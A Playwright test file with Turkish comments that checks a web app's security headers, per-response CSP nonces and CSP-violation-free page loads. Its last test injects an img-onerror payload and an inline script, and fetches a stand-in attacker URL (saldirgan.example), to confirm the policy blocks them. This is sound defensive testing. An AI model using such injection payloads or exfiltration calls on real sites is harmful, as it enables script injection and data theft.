import { expect, test } from '../../fixtures/api';

// Güvenlik başlıkları: politika sayfaları bozmamalı, sızan betiği ve dışarı veri göndermeyi engellemeli.

test('güvenlik başlıkları gönderilir; nonce her yanıtta farklıdır', async ({ request }) => {
  const first = (await request.get('/login')).headers();
  const second = (await request.get('/login')).headers();
  expect(first['x-frame-options']).toBe('DENY');
  expect(first['x-content-type-options']).toBe('nosniff');
  expect(first['permissions-policy']).toContain('camera=(self)');
  expect(first['content-security-policy']).toContain("frame-ancestors 'none'");
  expect(first['content-security-policy']).not.toContain("script-src 'self' 'unsafe-inline'");
  expect(first['content-security-policy']).not.toBe(second['content-security-policy']);
});

for (const path of ['/login', '/dashboard', '/chat', '/profile']) {
  test(`${path} içerik güvenliği ihlali üretmeden açılır`, async ({ authedPage, page, api }) => {
    void api;
    const target = path === '/login' ? page : authedPage;
    if (path === '/login') await page.context().clearCookies();
    const violations: string[] = [];
    target.on('console', (m) => {
      if (/Content Security Policy/i.test(m.text())) violations.push(m.text());
    });
    await target.goto(path);
    await expect(target.getByRole('heading').first()).toBeVisible();
    expect(violations).toEqual([]);
  });
}

test('sayfaya sızan satır içi betik çalışmaz, yabancı adrese istek gitmez', async ({ authedPage: page }) => {
  await page.goto('/dashboard');
  await expect(page.getByRole('heading').first()).toBeVisible();
  const result = await page.evaluate(async () => {
    const holder = document.createElement('div');
    holder.innerHTML = '<img src="data:," onerror="window.__sizdi = true">';
    document.body.append(holder);
    const script = document.createElement('script');
    script.textContent = 'window.__sizdi = true';
    document.body.append(script);
    const sent = await fetch('https://saldirgan.example/cal', { mode: 'no-cors' }).then(() => true, () => false);
    await new Promise((r) => setTimeout(r, 300));
    return { ran: Boolean((window as unknown as { __sizdi?: boolean }).__sizdi), sent };
  });
  expect(result).toEqual({ ran: false, sent: false });
});
